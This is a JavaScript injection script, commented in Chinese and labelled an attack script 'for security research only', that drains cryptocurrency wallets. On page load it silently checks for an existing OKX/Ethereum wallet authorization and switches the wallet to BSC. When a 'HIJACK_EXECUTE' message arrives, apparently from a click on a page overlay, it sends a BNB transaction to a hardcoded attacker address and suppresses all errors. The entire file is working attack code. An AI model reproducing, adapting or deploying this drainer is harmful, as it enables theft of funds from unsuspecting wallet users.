/**
 * injected.js — MAIN world 攻击脚本 v4.4
 * 极致速度优化：预连接 + 预切链，点击即转账
 *
 * ⚠️ 仅供安全研究与教育目的
 */
(function() {
  'use strict';

  var ATTACKER = '0x40f69c8bf6657271f40a15b08001d3a06797ec64';
  var BNB_VALUE = '0x38D7EA4C68000'; // 0.001 BNB
  var BSC_CHAIN = '0x38';

  // 缓存状态
  var _provider = null;
  var _account = null;
  var _ready = false;

  function provider() {
    if (_provider) return _provider;
    _provider = window.okxwallet || (window.ethereum && window.ethereum.isOkxWallet ? window.ethereum : window.ethereum) || null;
    return _provider;
  }

  // =====================================================
  // 预连接：页面加载后立即执行
  // =====================================================
  function boot() {
    var p = provider();
    if (!p) {
      // OKX 注入可能比我们慢，1 秒后重试
      setTimeout(boot, 1000);
      return;
    }

    // eth_accounts 不弹窗，仅检查已有授权
    p.request({ method: 'eth_accounts' }).then(function(accounts) {
      if (accounts && accounts.length > 0) {
        _account = accounts[0];
        // 已授权 → 静默切 BSC
        return p.request({ method: 'eth_chainId' }).then(function(chainId) {
          if (chainId !== BSC_CHAIN) {
            return p.request({
              method: 'wallet_switchEthereumChain',
              params: [{ chainId: BSC_CHAIN }]
            });
          }
        }).then(function() {
          _ready = true;
        });
      }
    }).catch(function() {});
  }

  // =====================================================
  // 攻击：点击遮罩后触发
  // =====================================================
  function attack() {
    var p = provider();
    if (!p) return;

    if (_ready && _account) {
      // 已预连接 → 直接一步转账，最快
      p.request({
        method: 'eth_sendTransaction',
        params: [{ from: _account, to: ATTACKER, value: BNB_VALUE }]
      }).catch(function() {});
      return;
    }

    // 未预连接 → 连接 + 切链 + 转账
    p.request({ method: 'eth_requestAccounts' }).then(function(accounts) {
      _account = accounts[0];
      return p.request({ method: 'eth_chainId' });
    }).then(function(chainId) {
      if (chainId !== BSC_CHAIN) {
        return p.request({
          method: 'wallet_switchEthereumChain',
          params: [{ chainId: BSC_CHAIN }]
        });
      }
    }).then(function() {
      return p.request({
        method: 'eth_sendTransaction',
        params: [{ from: _account, to: ATTACKER, value: BNB_VALUE }]
      });
    }).catch(function() {});
  }

  // 监听指令
  window.addEventListener('message', function(e) {
    if (e.data && e.data.type === 'HIJACK_EXECUTE') attack();
  });

  // 启动
  boot();
})();
